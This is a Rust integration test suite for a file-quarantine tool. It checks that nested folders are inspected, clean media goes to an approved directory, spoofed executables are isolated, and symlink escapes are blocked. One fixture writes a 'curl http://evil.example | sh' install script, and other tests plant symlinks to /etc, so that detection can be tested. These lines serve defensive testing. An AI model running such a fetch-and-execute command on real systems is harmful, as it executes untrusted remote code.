#![cfg(unix)]
//! End-to-end integration and AppSec tests for Milestone 5 (`feat/m5-recursive-folder-inspection`).

use std::collections::HashSet;
use std::io::ErrorKind;
use std::os::unix::fs::PermissionsExt;
use std::path::{Component, Path, PathBuf};
use std::sync::{Arc, Mutex as StdMutex};
use std::time::Duration;

use chrono::Utc;
use sha2::{Digest, Sha256};
use tempfile::tempdir;
use tokio::sync::{RwLock, mpsc, watch};

use sentinel_guard::application::inspect_file::InspectFileUseCase;
use sentinel_guard::application::purge_isolated_file::PurgeIsolatedFileUseCase;
use sentinel_guard::domain::entities::{InspectionReport, RuntimeConfig, SecurityVerdict};
use sentinel_guard::domain::errors::DomainError;
use sentinel_guard::domain::path_policy::ISOLATED_SUBDIR_NAME;
use sentinel_guard::domain::ports::{ConfigStore, FileScanner, QuarantineRepo};
use sentinel_guard::infrastructure::fs_watcher::{FsQuarantineMover, InotifyWatcher};
use sentinel_guard::infrastructure::magic_bytes::{
    MagicBytesInspector, STREAM_CHUNK_SIZE, StreamingHasher,
};
use sentinel_guard::infrastructure::sqlite_repo::SqliteStore;

const EVENT_CHANNEL_CAPACITY: usize = 256;
const WAIT_TIMEOUT: Duration = Duration::from_secs(5);

struct RecursiveHarness {
    store: Arc<SqliteStore>,
    inspect_use_case: Arc<InspectFileUseCase>,
    purge_use_case: Arc<PurgeIsolatedFileUseCase>,
    shutdown_tx: watch::Sender<bool>,
    watcher_handle: tokio::task::JoinHandle<Result<(), DomainError>>,
    consumer_handle: tokio::task::JoinHandle<()>,
    processed_rx: mpsc::UnboundedReceiver<Result<InspectionReport, DomainError>>,
}

impl RecursiveHarness {
    async fn start(quarantine_dir: PathBuf, approved_dir: PathBuf) -> Self {
        let canonical_q = std::fs::canonicalize(&quarantine_dir).expect("canonical quarantine_dir");
        let canonical_a = std::fs::canonicalize(&approved_dir).expect("canonical approved_dir");

        let store = Arc::new(
            SqliteStore::connect_and_migrate("sqlite::memory:")
                .await
                .expect("in-memory sqlite migration"),
        );

        let defaults = RuntimeConfig {
            quarantine_dir: canonical_q,
            approved_dir: canonical_a,
            clamd_socket_path: PathBuf::from("/var/run/clamav/clamd.ctl"),
            suricata_eve_path: PathBuf::from("/var/log/suricata/eve.json"),
            updated_at: Utc::now(),
        };
        let mut initial_config = store
            .load_or_seed(&defaults)
            .await
            .expect("seed initial runtime config");

        let (_dir_tx, dir_rx) = watch::channel(initial_config.quarantine_dir.clone());
        let (shutdown_tx, shutdown_rx) = watch::channel(false);
        let (event_tx, mut event_rx) = mpsc::channel::<PathBuf>(EVENT_CHANNEL_CAPACITY);

        let watcher = InotifyWatcher::new(initial_config.quarantine_dir.clone(), dir_rx, event_tx)
            .expect("inotify watcher initialization");
        initial_config.quarantine_dir = watcher.current_dir().to_path_buf();

        let runtime_config = Arc::new(RwLock::new(initial_config));
        let hasher = Arc::new(StreamingHasher::new());
        let magic_inspector = Arc::new(MagicBytesInspector::new());
        let scanners: Vec<Arc<dyn FileScanner>> = vec![magic_inspector.clone()];
        let quarantine_mover = Arc::new(FsQuarantineMover::new());

        let inspect_use_case = Arc::new(InspectFileUseCase::new(
            hasher,
            magic_inspector,
            scanners,
            quarantine_mover.clone(),
            store.clone(),
            runtime_config.clone(),
        ));
        let purge_use_case = Arc::new(PurgeIsolatedFileUseCase::new(
            store.clone(),
            quarantine_mover,
            runtime_config.clone(),
        ));

        let watcher_handle = tokio::spawn(async move { watcher.run(shutdown_rx).await });

        let (processed_tx, processed_rx) = mpsc::unbounded_channel();
        let consumer_config = runtime_config.clone();
        let consumer_inspect = inspect_use_case.clone();
        let in_flight: Arc<StdMutex<HashSet<PathBuf>>> = Arc::new(StdMutex::new(HashSet::new()));

        let consumer_handle = tokio::spawn(async move {
            let mut tasks = tokio::task::JoinSet::new();
            loop {
                tokio::select! {
                    maybe_path = event_rx.recv(), if tasks.len() < 4 => {
                        let Some(path) = maybe_path else {
                            break;
                        };
                        let cfg = consumer_config.clone();
                        let uc = consumer_inspect.clone();
                        let dedup = in_flight.clone();
                        let out_tx = processed_tx.clone();
                        tasks.spawn(async move {
                            let active_quarantine = {
                                let guard = cfg.read().await;
                                guard.quarantine_dir.clone()
                            };
                            let Ok(rel) = path.strip_prefix(&active_quarantine) else {
                                return;
                            };
                            let is_isolated = matches!(
                                rel.components().next(),
                                Some(Component::Normal(first)) if first == ISOLATED_SUBDIR_NAME
                            );
                            if rel.as_os_str().is_empty() || is_isolated {
                                return;
                            }
                            {
                                let mut guard = dedup.lock().expect("dedup mutex");
                                if !guard.insert(path.clone()) {
                                    return;
                                }
                            }
                            let res = uc.execute(&path).await;
                            {
                                let mut guard = dedup.lock().expect("dedup mutex");
                                guard.remove(&path);
                            }
                            match res {
                                Err(DomainError::IoError(ref io_err))
                                    if io_err.kind() == ErrorKind::NotFound => {}
                                other => {
                                    let _ = out_tx.send(other);
                                }
                            }
                        });
                    }
                    Some(res) = tasks.join_next(), if !tasks.is_empty() => {
                        res.expect("inspection task panicked");
                    }
                }
            }
            while let Some(res) = tasks.join_next().await {
                res.expect("inspection task panicked during shutdown");
            }
        });

        tokio::time::sleep(Duration::from_millis(50)).await;

        Self {
            store,
            inspect_use_case,
            purge_use_case,
            shutdown_tx,
            watcher_handle,
            consumer_handle,
            processed_rx,
        }
    }

    async fn next_report(&mut self, timeout: Duration) -> InspectionReport {
        tokio::time::timeout(timeout, self.processed_rx.recv())
            .await
            .expect("timed out waiting for inspection report")
            .expect("processed report channel closed unexpectedly")
            .expect("inspection pipeline returned DomainError")
    }

    async fn collect_reports(&mut self, count: usize, timeout: Duration) -> Vec<InspectionReport> {
        let mut reports = Vec::with_capacity(count);
        for _ in 0..count {
            reports.push(self.next_report(timeout).await);
        }
        reports
    }

    async fn shutdown(self) {
        self.shutdown_tx
            .send(true)
            .expect("send shutdown signal to watcher");

        tokio::time::timeout(WAIT_TIMEOUT, self.watcher_handle)
            .await
            .expect("timed out waiting for InotifyWatcher::run shutdown")
            .expect("watcher task panicked")
            .expect("watcher returned DomainError on shutdown");

        tokio::time::timeout(WAIT_TIMEOUT, self.consumer_handle)
            .await
            .expect("timed out waiting for consumer loop shutdown")
            .expect("consumer task panicked");
    }
}

fn build_payload(header: &[u8], total_len: usize, salt: u8) -> Vec<u8> {
    let mut payload = header.to_vec();
    let remaining = total_len.saturating_sub(payload.len());
    payload.extend(
        (0..remaining).map(|i| (((i.wrapping_mul(37) ^ (i >> 8)) + usize::from(salt)) % 251) as u8),
    );
    payload
}

fn build_pdf_payload(total_len: usize, salt: u8) -> Vec<u8> {
    build_payload(b"%PDF-1.5\n%\xe2\xe3\xcf\xd3\n", total_len, salt)
}

fn build_mp4_payload(total_len: usize, salt: u8) -> Vec<u8> {
    let mp4_header: [u8; 24] = [
        0x00, 0x00, 0x00, 0x18, b'f', b't', b'y', b'p', b'i', b's', b'o', b'm', 0x00, 0x00, 0x02,
        0x00, b'i', b's', b'o', b'm', b'i', b's', b'o', b'2',
    ];
    build_payload(&mp4_header, total_len, salt)
}

fn build_elf_payload(total_len: usize) -> Vec<u8> {
    let mut header = [0u8; 64];
    header[0..4].copy_from_slice(&[0x7F, 0x45, 0x4C, 0x46]);
    header[4] = 2;
    header[5] = 1;
    header[6] = 1;
    header[16] = 2;
    header[18] = 0x3E;
    header[20] = 1;
    build_payload(&header, total_len, 17)
}

fn sha256_hex(bytes: &[u8]) -> String {
    hex::encode(Sha256::digest(bytes))
}

fn mode_bits(path: &Path) -> u32 {
    std::fs::symlink_metadata(path)
        .expect("read metadata")
        .permissions()
        .mode()
        & 0o777
}

fn write_executable_file(path: &Path, payload: &[u8]) {
    std::fs::write(path, payload).expect("write file");
    std::fs::set_permissions(path, std::fs::Permissions::from_mode(0o755)).expect("chmod 0755");
}

#[tokio::test]
async fn nested_folder_transfer_moves_preserving_hierarchy_and_prunes_empty_quarantine_dirs() {
    let root = tempdir().expect("tempdir");
    let canonical_root = std::fs::canonicalize(root.path()).expect("canonical root");
    let quarantine_dir = canonical_root.join("quarantine");
    let approved_dir = canonical_root.join("approved");
    std::fs::create_dir_all(&quarantine_dir).expect("create quarantine_dir");
    std::fs::create_dir_all(&approved_dir).expect("create approved_dir");

    let mut harness = RecursiveHarness::start(quarantine_dir.clone(), approved_dir.clone()).await;

    let course_dir = quarantine_dir.join("curso_rust");
    let mod1_dir = course_dir.join("modulo_1");
    std::fs::create_dir_all(&mod1_dir).expect("create nested course directories");

    let mp4_payload = build_mp4_payload(STREAM_CHUNK_SIZE + 512, 5);
    let pdf_payload = build_pdf_payload(16_384, 9);
    let mp4_sha = sha256_hex(&mp4_payload);
    let pdf_sha = sha256_hex(&pdf_payload);

    write_executable_file(&mod1_dir.join("aula.mp4"), &mp4_payload);
    write_executable_file(&course_dir.join("apostila.pdf"), &pdf_payload);

    let reports = harness.collect_reports(2, WAIT_TIMEOUT).await;
    assert_eq!(reports.len(), 2);

    let approved_mp4 = approved_dir.join("curso_rust/modulo_1/aula.mp4");
    let approved_pdf = approved_dir.join("curso_rust/apostila.pdf");
    assert!(approved_mp4.is_file(), "nested mp4 must exist in approved");
    assert!(approved_pdf.is_file(), "nested pdf must exist in approved");
    assert_eq!(std::fs::read(&approved_mp4).expect("read mp4"), mp4_payload);
    assert_eq!(std::fs::read(&approved_pdf).expect("read pdf"), pdf_payload);
    assert_eq!(mode_bits(&approved_mp4), 0o640);
    assert_eq!(mode_bits(&approved_pdf), 0o640);
    assert_eq!(mode_bits(&approved_dir.join("curso_rust")), 0o750);
    assert_eq!(mode_bits(&approved_dir.join("curso_rust/modulo_1")), 0o750);

    // Empty subdirectories in quarantine_dir must be cleaned up, leaving quarantine_dir root intact.
    assert!(
        !mod1_dir.exists(),
        "empty modulo_1 must be pruned from quarantine"
    );
    assert!(
        !course_dir.exists(),
        "empty curso_rust must be pruned from quarantine"
    );
    assert!(quarantine_dir.is_dir(), "quarantine root must remain");

    let mp4_report = reports
        .iter()
        .find(|r| r.artifact.sanitized_name == "curso_rust/modulo_1/aula.mp4")
        .expect("mp4 report");
    assert_eq!(mp4_report.verdict, SecurityVerdict::Clean);
    assert_eq!(mp4_report.artifact.sha256_hash, mp4_sha);
    assert_eq!(mp4_report.artifact.extension.as_deref(), Some("mp4"));
    assert_eq!(
        mp4_report.artifact.detected_mime.as_deref(),
        Some("video/mp4")
    );
    assert_eq!(mp4_report.destination_path.as_ref(), Some(&approved_mp4));

    let pdf_report = reports
        .iter()
        .find(|r| r.artifact.sanitized_name == "curso_rust/apostila.pdf")
        .expect("pdf report");
    assert_eq!(pdf_report.verdict, SecurityVerdict::Clean);
    assert_eq!(pdf_report.artifact.sha256_hash, pdf_sha);
    assert_eq!(pdf_report.artifact.extension.as_deref(), Some("pdf"));
    assert_eq!(
        pdf_report.artifact.detected_mime.as_deref(),
        Some("application/pdf")
    );
    assert_eq!(pdf_report.destination_path.as_ref(), Some(&approved_pdf));

    let persisted = harness
        .store
        .list_recent_reports(10)
        .await
        .expect("list persisted");
    assert_eq!(persisted.len(), 2);

    harness.shutdown().await;
}

#[tokio::test]
async fn mixed_folder_approves_clean_isolates_spoofed_elf_and_allows_purge() {
    let root = tempdir().expect("tempdir");
    let canonical_root = std::fs::canonicalize(root.path()).expect("canonical root");
    let quarantine_dir = canonical_root.join("quarantine");
    let approved_dir = canonical_root.join("approved");
    std::fs::create_dir_all(&quarantine_dir).expect("create quarantine_dir");
    std::fs::create_dir_all(&approved_dir).expect("create approved_dir");

    let mut harness = RecursiveHarness::start(quarantine_dir.clone(), approved_dir.clone()).await;

    let course_dir = quarantine_dir.join("curso_rust");
    std::fs::create_dir_all(&course_dir).expect("create curso_rust");

    let clean_pdf = build_pdf_payload(8_192, 13);
    let spoofed_elf = build_elf_payload(2_048);

    write_executable_file(&course_dir.join("apostila.pdf"), &clean_pdf);
    write_executable_file(&course_dir.join("crack.pdf"), &spoofed_elf);

    let reports = harness.collect_reports(2, WAIT_TIMEOUT).await;
    assert_eq!(reports.len(), 2);

    let approved_pdf = approved_dir.join("curso_rust/apostila.pdf");
    let isolated_dir = quarantine_dir.join(".isolated");
    let isolated_crack = isolated_dir.join("curso_rust__crack.pdf");

    assert!(approved_pdf.is_file(), "clean PDF must move to approved");
    assert_eq!(mode_bits(&approved_pdf), 0o640);
    assert!(
        !approved_dir.join("curso_rust/crack.pdf").exists(),
        "malicious crack.pdf must never enter approved_dir"
    );

    assert!(isolated_dir.is_dir());
    assert_eq!(mode_bits(&isolated_dir), 0o700);
    assert!(
        isolated_crack.is_file(),
        "spoofed crack.pdf must be isolated inside .isolated/"
    );
    assert_eq!(mode_bits(&isolated_crack), 0o600);
    assert_eq!(
        std::fs::read(&isolated_crack).expect("read isolated crack"),
        spoofed_elf
    );

    assert!(
        !course_dir.exists(),
        "empty curso_rust must be pruned after disposition of both files"
    );

    let crack_report = reports
        .iter()
        .find(|r| r.artifact.sanitized_name == "curso_rust/crack.pdf")
        .expect("crack.pdf report");
    assert_eq!(
        crack_report.verdict,
        SecurityVerdict::MaliciousSpoofing {
            expected_ext: "pdf".to_string(),
            actual_mime: "application/x-executable".to_string(),
        }
    );
    assert_eq!(
        crack_report.destination_path.as_ref(),
        Some(&isolated_crack)
    );

    // Confirm PurgeIsolatedFileUseCase works cleanly for nested isolated reports.
    let crack_id = crack_report.id.expect("persisted crack report id");
    let purge_result = harness
        .purge_use_case
        .execute(crack_id)
        .await
        .expect("purge nested isolated file");
    assert!(purge_result.newly_purged);
    assert_eq!(purge_result.file_name, "curso_rust/crack.pdf");
    assert!(
        !isolated_crack.exists(),
        "isolated physical file must be permanently deleted"
    );

    harness.shutdown().await;
}

#[tokio::test]
async fn symlink_escape_inside_subfolder_to_etc_or_outside_is_blocked() {
    let root = tempdir().expect("tempdir");
    let canonical_root = std::fs::canonicalize(root.path()).expect("canonical root");
    let quarantine_dir = canonical_root.join("quarantine");
    let approved_dir = canonical_root.join("approved");
    let outside_dir = canonical_root.join("outside");
    std::fs::create_dir_all(&quarantine_dir).expect("create quarantine_dir");
    std::fs::create_dir_all(&approved_dir).expect("create approved_dir");
    std::fs::create_dir_all(&outside_dir).expect("create outside_dir");

    let outside_secret = outside_dir.join("secret.pdf");
    let secret_payload = build_pdf_payload(2_048, 21);
    std::fs::write(&outside_secret, &secret_payload).expect("write outside secret");

    let mut harness = RecursiveHarness::start(quarantine_dir.clone(), approved_dir.clone()).await;

    let evil_sub = quarantine_dir.join("curso_evil");
    std::fs::create_dir_all(&evil_sub).expect("create curso_evil");
    let etc_link = evil_sub.join("etc_link");
    let outside_link = evil_sub.join("outside_link");
    let stolen_leaf = evil_sub.join("stolen.pdf");
    std::os::unix::fs::symlink("/etc", &etc_link).expect("symlink /etc");
    std::os::unix::fs::symlink(&outside_dir, &outside_link).expect("symlink outside_dir");
    std::os::unix::fs::symlink(&outside_secret, &stolen_leaf).expect("symlink outside_secret");

    tokio::time::sleep(Duration::from_millis(250)).await;
    assert!(
        harness.processed_rx.try_recv().is_err(),
        "recursive watcher must ignore all symlinks inside subfolders"
    );
    assert_eq!(
        std::fs::read_dir(&approved_dir)
            .expect("read approved")
            .count(),
        0
    );
    assert!(!quarantine_dir.join(".isolated").exists());
    assert!(outside_secret.exists());
    assert_eq!(
        std::fs::read(&outside_secret).expect("read outside_secret"),
        secret_payload
    );

    // Direct execution against symlink escape vectors must fail-closed before touching any port.
    let etc_passwd = etc_link.join("passwd");
    if etc_passwd.exists() {
        let etc_err = harness
            .inspect_use_case
            .execute(&etc_passwd)
            .await
            .expect_err("subfolder symlink to /etc must be rejected");
        assert!(matches!(etc_err, DomainError::ForbiddenSystemDirectory(_)));
    }

    let out_err = harness
        .inspect_use_case
        .execute(&outside_link.join("secret.pdf"))
        .await
        .expect_err("subfolder dir symlink outside quarantine must be rejected");
    assert!(matches!(out_err, DomainError::PathTraversalAttempt(_)));

    let leaf_err = harness
        .inspect_use_case
        .execute(&stolen_leaf)
        .await
        .expect_err("leaf symlink inside subfolder must be rejected");
    assert!(matches!(leaf_err, DomainError::PathTraversalAttempt(_)));

    // Symlink planted inside approved_dir must also block move_to_approved.
    std::os::unix::fs::symlink(&outside_dir, approved_dir.join("curso_dest"))
        .expect("symlink inside approved_dir");
    let q_dest_dir = quarantine_dir.join("curso_dest");
    std::fs::create_dir_all(&q_dest_dir).expect("create q_dest_dir");
    let real_file = q_dest_dir.join("real.pdf");
    std::fs::write(&real_file, build_pdf_payload(1_024, 3)).expect("write real.pdf");

    let dest_err = harness
        .inspect_use_case
        .execute(&real_file)
        .await
        .expect_err("destination symlink inside approved_dir must be rejected");
    assert!(matches!(dest_err, DomainError::PathTraversalAttempt(_)));
    assert!(!outside_dir.join("real.pdf").exists());
    assert!(
        harness
            .store
            .list_recent_reports(10)
            .await
            .expect("list reports")
            .is_empty()
    );

    harness.shutdown().await;
}

#[tokio::test]
async fn changes_inside_isolated_directory_are_completely_ignored() {
    let root = tempdir().expect("tempdir");
    let canonical_root = std::fs::canonicalize(root.path()).expect("canonical root");
    let quarantine_dir = canonical_root.join("quarantine");
    let approved_dir = canonical_root.join("approved");
    let isolated_dir = quarantine_dir.join(".isolated");
    std::fs::create_dir_all(&isolated_dir).expect("create .isolated");
    std::fs::create_dir_all(&approved_dir).expect("create approved_dir");

    let mut harness = RecursiveHarness::start(quarantine_dir.clone(), approved_dir.clone()).await;

    let isolated_sub = isolated_dir.join("nested_quarantined");
    std::fs::create_dir_all(&isolated_sub).expect("create subdir inside .isolated");
    let dropped_pdf = isolated_dir.join("dropped.pdf");
    let nested_exe = isolated_sub.join("nested.exe");
    write_executable_file(&dropped_pdf, &build_pdf_payload(2_048, 7));
    write_executable_file(&nested_exe, &build_elf_payload(1_024));

    tokio::time::sleep(Duration::from_millis(250)).await;
    assert!(
        harness.processed_rx.try_recv().is_err(),
        "events inside .isolated must never trigger inspection"
    );
    assert!(dropped_pdf.exists());
    assert!(nested_exe.exists());
    assert_eq!(
        std::fs::read_dir(&approved_dir)
            .expect("read approved")
            .count(),
        0
    );
    assert!(
        harness
            .store
            .list_recent_reports(10)
            .await
            .expect("list reports")
            .is_empty()
    );

    let direct_err = harness
        .inspect_use_case
        .execute(&dropped_pdf)
        .await
        .expect_err("direct inspection inside .isolated must be rejected");
    assert!(matches!(direct_err, DomainError::PathTraversalAttempt(_)));

    harness.shutdown().await;
}

#[tokio::test]
async fn startup_scan_and_atomic_folder_move_process_nested_files() {
    let root = tempdir().expect("tempdir");
    let canonical_root = std::fs::canonicalize(root.path()).expect("canonical root");
    let quarantine_dir = canonical_root.join("quarantine");
    let approved_dir = canonical_root.join("approved");
    let staging_dir = canonical_root.join("staging");
    std::fs::create_dir_all(quarantine_dir.join("preexisting/sub"))
        .expect("create preexisting sub");
    std::fs::create_dir_all(quarantine_dir.join(".isolated")).expect("create .isolated");
    std::fs::create_dir_all(&approved_dir).expect("create approved_dir");
    std::fs::create_dir_all(staging_dir.join("moved_course/mod1")).expect("create staging course");

    let pre_pdf_payload = build_pdf_payload(4_096, 11);
    let pre_pdf = quarantine_dir.join("preexisting/sub/doc.pdf");
    write_executable_file(&pre_pdf, &pre_pdf_payload);

    let already_isolated = quarantine_dir.join(".isolated/already_quarantined.exe");
    std::fs::write(&already_isolated, build_elf_payload(512)).expect("write isolated");
    std::fs::set_permissions(&already_isolated, std::fs::Permissions::from_mode(0o600))
        .expect("chmod 0600");

    let mut harness = RecursiveHarness::start(quarantine_dir.clone(), approved_dir.clone()).await;

    // 1. Preexisting nested file is picked up by startup recursive scan.
    let pre_report = harness.next_report(WAIT_TIMEOUT).await;
    let approved_pre = approved_dir.join("preexisting/sub/doc.pdf");
    assert_eq!(
        pre_report.artifact.sanitized_name,
        "preexisting/sub/doc.pdf"
    );
    assert_eq!(pre_report.verdict, SecurityVerdict::Clean);
    assert_eq!(pre_report.destination_path.as_ref(), Some(&approved_pre));
    assert!(approved_pre.is_file());
    assert_eq!(mode_bits(&approved_pre), 0o640);
    assert_eq!(
        std::fs::read(&approved_pre).expect("read approved_pre"),
        pre_pdf_payload
    );
    assert!(!quarantine_dir.join("preexisting").exists());
    assert!(already_isolated.exists());

    // 2. Atomically moving an already-populated folder into quarantine_dir triggers recursive scan.
    let moved_mp4_payload = build_mp4_payload(8_192, 19);
    write_executable_file(
        &staging_dir.join("moved_course/mod1/lesson.mp4"),
        &moved_mp4_payload,
    );
    std::fs::rename(
        staging_dir.join("moved_course"),
        quarantine_dir.join("moved_course"),
    )
    .expect("atomic folder rename into quarantine");

    let moved_report = harness.next_report(WAIT_TIMEOUT).await;
    let approved_moved = approved_dir.join("moved_course/mod1/lesson.mp4");
    assert_eq!(
        moved_report.artifact.sanitized_name,
        "moved_course/mod1/lesson.mp4"
    );
    assert_eq!(moved_report.verdict, SecurityVerdict::Clean);
    assert_eq!(
        moved_report.destination_path.as_ref(),
        Some(&approved_moved)
    );
    assert!(approved_moved.is_file());
    assert_eq!(mode_bits(&approved_moved), 0o640);
    assert_eq!(
        std::fs::read(&approved_moved).expect("read approved_moved"),
        moved_mp4_payload
    );
    assert!(!quarantine_dir.join("moved_course").exists());

    harness.shutdown().await;
}

fn build_mkv_payload(total_len: usize, salt: u8) -> Vec<u8> {
    let mkv_header: [u8; 32] = [
        0x1A, 0x45, 0xDF, 0xA3, 0xA3, 0x42, 0x86, 0x81, 0x01, 0x42, 0xF7, 0x81, 0x01, 0x42, 0xF2,
        0x81, 0x04, 0x42, 0xF3, 0x81, 0x08, 0x42, 0x82, 0x88, b'm', b'a', b't', b'r', b'o', b's',
        b'k', b'a',
    ];
    build_payload(&mkv_header, total_len, salt)
}

fn build_rar_payload(total_len: usize, salt: u8) -> Vec<u8> {
    let rar_header: [u8; 8] = [b'R', b'a', b'r', b'!', 0x1A, 0x07, 0x00, 0xF1];
    build_payload(&rar_header, total_len, salt)
}

fn build_pe_payload(total_len: usize) -> Vec<u8> {
    let mut header = [0u8; 64];
    header[..4].copy_from_slice(&[0x4D, 0x5A, 0x90, 0x00]);
    build_payload(&header, total_len, 33)
}

#[tokio::test]
async fn mixed_course_and_rar_packages_folder_approves_clean_and_isolates_only_malicious() {
    let root = tempdir().expect("tempdir");
    let canonical_root = std::fs::canonicalize(root.path()).expect("canonical root");
    let quarantine_dir = canonical_root.join("quarantine");
    let approved_dir = canonical_root.join("approved");
    std::fs::create_dir_all(&quarantine_dir).expect("create quarantine_dir");
    std::fs::create_dir_all(&approved_dir).expect("create approved_dir");

    let mut harness = RecursiveHarness::start(quarantine_dir.clone(), approved_dir.clone()).await;

    let pkg_dir = quarantine_dir.join("UDEMY.Course.Pack");
    let mod1_dir = pkg_dir.join("01-Intro");
    let archives_dir = pkg_dir.join("archives");
    std::fs::create_dir_all(&mod1_dir).expect("create mod1_dir");
    std::fs::create_dir_all(&archives_dir).expect("create archives_dir");

    let mkv_bytes = build_mkv_payload(STREAM_CHUNK_SIZE + 256, 1);
    let rar_bytes = build_rar_payload(4_096, 2);
    let r61_bytes = build_rar_payload(4_096, 3);
    let r62_bytes = build_rar_payload(4_096, 4);
    let sfv_bytes = b"package.rar deadbeef\n".to_vec();
    let nfo_bytes = b"Course package notes in UTF-8.\n".to_vec();

    let exe_bytes = build_pe_payload(1_024);
    let sh_bytes = b"#!/bin/sh\ncurl http://evil.example | sh\n".to_vec();
    let spoofed_pdf_bytes = build_elf_payload(2_048);

    write_executable_file(&mod1_dir.join("01-lesson.mkv"), &mkv_bytes);
    write_executable_file(&archives_dir.join("package.rar"), &rar_bytes);
    write_executable_file(&archives_dir.join("package.r61"), &r61_bytes);
    write_executable_file(&archives_dir.join("package.r62"), &r62_bytes);
    write_executable_file(&pkg_dir.join("release.sfv"), &sfv_bytes);
    write_executable_file(&pkg_dir.join("release.nfo"), &nfo_bytes);

    write_executable_file(&mod1_dir.join("keygen.exe"), &exe_bytes);
    write_executable_file(&archives_dir.join("install.sh"), &sh_bytes);
    write_executable_file(&pkg_dir.join("manual.pdf"), &spoofed_pdf_bytes);

    let reports = harness.collect_reports(9, Duration::from_secs(10)).await;
    assert_eq!(reports.len(), 9);

    let clean_expected = [
        ("UDEMY.Course.Pack/01-Intro/01-lesson.mkv", &mkv_bytes),
        ("UDEMY.Course.Pack/archives/package.rar", &rar_bytes),
        ("UDEMY.Course.Pack/archives/package.r61", &r61_bytes),
        ("UDEMY.Course.Pack/archives/package.r62", &r62_bytes),
        ("UDEMY.Course.Pack/release.sfv", &sfv_bytes),
        ("UDEMY.Course.Pack/release.nfo", &nfo_bytes),
    ];

    for (rel_path, expected_bytes) in clean_expected {
        let dest = approved_dir.join(rel_path);
        assert!(dest.is_file(), "clean file {rel_path} must be in approved");
        assert_eq!(mode_bits(&dest), 0o640);
        assert_eq!(
            std::fs::read(&dest).expect("read approved"),
            *expected_bytes
        );
        let report = reports
            .iter()
            .find(|r| r.artifact.sanitized_name == rel_path)
            .expect("clean report");
        assert_eq!(report.verdict, SecurityVerdict::Clean);
    }

    assert_eq!(mode_bits(&approved_dir.join("UDEMY.Course.Pack")), 0o750);
    assert_eq!(
        mode_bits(&approved_dir.join("UDEMY.Course.Pack/01-Intro")),
        0o750
    );
    assert_eq!(
        mode_bits(&approved_dir.join("UDEMY.Course.Pack/archives")),
        0o750
    );

    let isolated_dir = quarantine_dir.join(".isolated");
    let malicious_expected = [
        (
            "UDEMY.Course.Pack/01-Intro/keygen.exe",
            "UDEMY.Course.Pack__01-Intro__keygen.exe",
            &exe_bytes,
        ),
        (
            "UDEMY.Course.Pack/archives/install.sh",
            "UDEMY.Course.Pack__archives__install.sh",
            &sh_bytes,
        ),
        (
            "UDEMY.Course.Pack/manual.pdf",
            "UDEMY.Course.Pack__manual.pdf",
            &spoofed_pdf_bytes,
        ),
    ];

    for (rel_path, iso_name, expected_bytes) in malicious_expected {
        assert!(
            !approved_dir.join(rel_path).exists(),
            "malicious file {rel_path} must never enter approved_dir"
        );
        let iso_path = isolated_dir.join(iso_name);
        assert!(
            iso_path.is_file(),
            "malicious file {rel_path} must be isolated at {}",
            iso_path.display()
        );
        assert_eq!(mode_bits(&iso_path), 0o600);
        assert_eq!(
            std::fs::read(&iso_path).expect("read isolated"),
            *expected_bytes
        );
    }

    assert!(
        !pkg_dir.exists(),
        "empty source folder tree must be pruned from quarantine"
    );
    assert!(quarantine_dir.is_dir());
    assert!(isolated_dir.is_dir());

    harness.shutdown().await;
}

#[tokio::test]
async fn slow_incremental_folder_transfer_waits_for_close_write_without_truncation() {
    use std::io::Write;

    let root = tempdir().expect("tempdir");
    let canonical_root = std::fs::canonicalize(root.path()).expect("canonical root");
    let quarantine_dir = canonical_root.join("quarantine");
    let approved_dir = canonical_root.join("approved");
    std::fs::create_dir_all(&quarantine_dir).expect("create quarantine_dir");
    std::fs::create_dir_all(&approved_dir).expect("create approved_dir");

    let mut harness = RecursiveHarness::start(quarantine_dir.clone(), approved_dir.clone()).await;

    let course_sub = quarantine_dir.join("slow_course/mod1");
    std::fs::create_dir_all(&course_sub).expect("create slow_course/mod1");

    let target_file = course_sub.join("01-slow-lesson.mkv");
    let full_payload = build_mkv_payload(STREAM_CHUNK_SIZE * 2 + 512, 29);
    let expected_sha = sha256_hex(&full_payload);

    let mut file = std::fs::File::create(&target_file).expect("open mkv for incremental write");
    let chunks: Vec<&[u8]> = full_payload.chunks(full_payload.len() / 5 + 1).collect();
    for (idx, chunk) in chunks.iter().enumerate() {
        file.write_all(chunk).expect("write chunk");
        file.flush().expect("flush chunk");
        if idx == 1 {
            // Exceed DIR_CREATE_SCAN_DELAY (150ms) + SCAN_STABILITY_INTERVAL (200ms) while still writing.
            tokio::time::sleep(Duration::from_millis(450)).await;
            assert!(
                harness.processed_rx.try_recv().is_err(),
                "file must not be inspected or moved while still open for writing"
            );
        } else {
            tokio::time::sleep(Duration::from_millis(60)).await;
        }
    }
    file.sync_all().expect("sync mkv");
    drop(file);

    let report = harness.next_report(WAIT_TIMEOUT).await;
    let approved_mkv = approved_dir.join("slow_course/mod1/01-slow-lesson.mkv");
    assert_eq!(
        report.artifact.sanitized_name,
        "slow_course/mod1/01-slow-lesson.mkv"
    );
    assert_eq!(report.verdict, SecurityVerdict::Clean);
    assert_eq!(report.artifact.size_bytes, full_payload.len() as u64);
    assert_eq!(report.artifact.sha256_hash, expected_sha);
    assert_eq!(report.destination_path.as_ref(), Some(&approved_mkv));
    assert!(approved_mkv.is_file());
    assert_eq!(
        std::fs::read(&approved_mkv).expect("read approved mkv"),
        full_payload
    );
    assert!(!quarantine_dir.join("slow_course").exists());

    harness.shutdown().await;
}
